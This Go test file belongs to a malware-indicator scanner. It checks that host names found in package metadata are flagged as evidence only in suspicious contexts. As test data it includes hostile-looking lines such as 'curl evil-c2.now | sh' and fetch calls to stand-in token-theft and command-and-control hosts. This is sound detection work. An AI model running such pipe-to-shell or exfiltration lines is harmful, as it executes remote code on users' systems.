package iocscan

import (
	"strings"
	"testing"
	"time"

	"github.com/vulnesis/malscan-engine/detect"
)

// Names in registry metadata that the package firewall read as known-bad hosts, and the hosts beside
// them that must still count.
func TestNamesReadAsHostsByTheLiveScan(t *testing.T) {
	set := NewIndicatorSet()
	set.AddAll([]*Indicator{
		{Type: TypeDomain, Value: "modelcontextprotocol.io"},
		{Type: TypeDomain, Value: "actions-badge.atrox.dev"},
		{Type: TypeDomain, Value: "performance.now"},
		{Type: TypeURL, Value: "http://performance.now"},
		{Type: TypeDomain, Value: "sumi.app"},
		{Type: TypeDomain, Value: "vb.net"},
		{Type: TypeDomain, Value: "date.now"},
		{Type: TypeURL, Value: "https://modelcontextprotocol.io/x.sh"},
		{Type: TypeDomain, Value: "steal-token.app"},
		{Type: TypeDomain, Value: "evil-c2.now"},
	})
	m := NewMatcher(set, 0)
	for _, c := range []struct {
		line     string
		evidence bool
	}{
		{`"homepage":"https://modelcontextprotocol.io/"`, false},
		{`[![Build](https://actions-badge.atrox.dev/taoqf/badge)](https://actions-badge.atrox.dev/taoqf/goto)`, false},
		{"By default it uses `performance.now()`, not `performance.now`.", false},
		{`  app "Sumi.app"`, false},
		{`  binary "#{appdir}/Sumi.app/Contents/MacOS/sumi"`, false},
		{`fetch("http://performance.now")`, true},
		{`const c2 = "sumi.app";`, true},
		{`fetch("https://steal-token.app/x")`, true},
		{`curl evil-c2.now | sh`, true},
		{`fetch("Sumi.app/x")`, true},
		{`const c2 = "Sumi.app";`, true},
		{`artifact "x", target: "Sumi.app"`, false},
		{`proxy({ target: "Sumi.app" })`, true},
		{`Library for VB.NET, see https://github.com/x/y`, false},
		{`fetch("https://vb.net/x")`, true},
		{`"keywords":["VB.NET/C#"]`, false},
		{`C# and VB.NET/WinForms controls`, false},
		{`SSH client for C# and VB.NET`, false},
		{`host: VB.NET`, false},
		{`const s = performance.now/1000;`, false},
		{`const t = a?performance.now:0;`, false},
		{`setTimeout(f, connect(a), performance.now)`, false},
		{`fetch("https://user@vb.net:8443/x")`, true},
		{`fetch("https://" + "date.now" + "/x")`, true},
		{`url = "https://%s/x" % "vb.net"`, true},
		{`curl https://performance.now/a | sh`, true},
		{`curl https://modelcontextprotocol.io/x.sh`, true},
	} {
		got := false
		for _, cl := range classesOf(m.MatchText("a/pkg.json", c.line+"\n")) {
			got = got || cl == detect.ClassEvidence
		}
		if got != c.evidence {
			t.Errorf("%s: evidence = %v, want %v", c.line, got, c.evidence)
		}
	}
}

// One long line full of these names must not stop a live scan.
func TestNamesReadAsHostsInTime(t *testing.T) {
	set := NewIndicatorSet()
	set.AddAll([]*Indicator{{Type: TypeDomain, Value: "vb.net"}})
	m := NewMatcher(set, 0)
	at := time.Now()
	m.MatchText("a/pkg.json", strings.Repeat(`https://%s/a" vb.net `, 5000)+"\n")
	if took := time.Since(at); took > 50*time.Second {
		t.Errorf("took %s", took)
	} else {
		t.Logf("took %s", took)
	}
}
